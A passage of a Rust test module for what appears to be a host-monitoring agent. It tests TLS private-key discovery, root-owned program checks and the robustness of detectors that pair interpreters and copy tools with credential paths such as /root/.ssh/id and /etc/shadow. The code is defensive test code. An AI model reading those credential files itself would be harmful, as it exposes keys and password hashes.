            std::fs::write(d.join(f), "x").unwrap();
        }
        for n in 1..=11 {
            std::fs::write(d.join(site).join(format!("privkey{}.pem", n)), "x").unwrap();
            std::fs::write(d.join(site).join(format!("cert{}.pem", n)), "x").unwrap();
        }
        std::fs::create_dir_all(d.join("etc/letsencrypt/live/copy.example.com")).unwrap();
        let copy = d.join("etc/letsencrypt/live/copy.example.com/privkey.pem");
        std::fs::write(copy, "x").unwrap();
        let got = tls_keys(&d, &Places::default());
        let names: Vec<_> = got
            .iter()
            .map(|(p, _)| basename(p.to_str().unwrap()))
            .collect();
        let want = [
            "a.key",
            "b",
            "privkey10.pem",
            "privkey11.pem",
            "privkey.pem",
        ];
        assert_eq!(names, want);
        std::fs::remove_dir_all(&d).unwrap();
    }

    #[cfg(unix)]
    #[test]
    fn programs_that_only_root_can_change() {
        assert!(version_of("bin/ls").is_none());
        let f = std::env::temp_dir().join(format!("tripvex-own-{}", std::process::id()));
        std::fs::write(&f, "x").unwrap();
        assert!(
            version_of(f.to_str().unwrap()).is_none(),
            "a temp directory"
        );
        std::fs::remove_file(&f).unwrap();
        // (Of root's, with nothing above it that others can write to. A link to
        // the program itself on some systems.)
        let env = std::fs::canonicalize("/usr/bin/env").unwrap();
        assert!(version_of(env.to_str().unwrap()).is_some());
    }

    /// Whatever stands there, it must not stop the agent.
    #[test]
    fn anything_can_be_read() {
        anything::texts(include_str!("secrets.rs"), |r, t| {
            let name = r.of(&[
                "python3", "perl", "php", "ruby", "bash", "cp", "tar", "grep", "file",
            ]);
            hands_over(name, t, Path::new("/root/.ssh/id"));
            title(name, runs(name, t));
            worker(t);
            private_key(t.as_bytes());
            means(t, Path::new("/etc/shadow"));
            version_of(t);
            let p = anything::process(r, name, t);
            script(&p);
            renews_certificates(&p);
            starter(&p, std::slice::from_ref(&p));
            behind(&[p.clone(), p.clone()], &p, &|_| t.len() % 2 == 0);
            names::by_name(t);
            names::surely(t);
            searches(name, &p, std::slice::from_ref(&p), true);
        });
    }
}
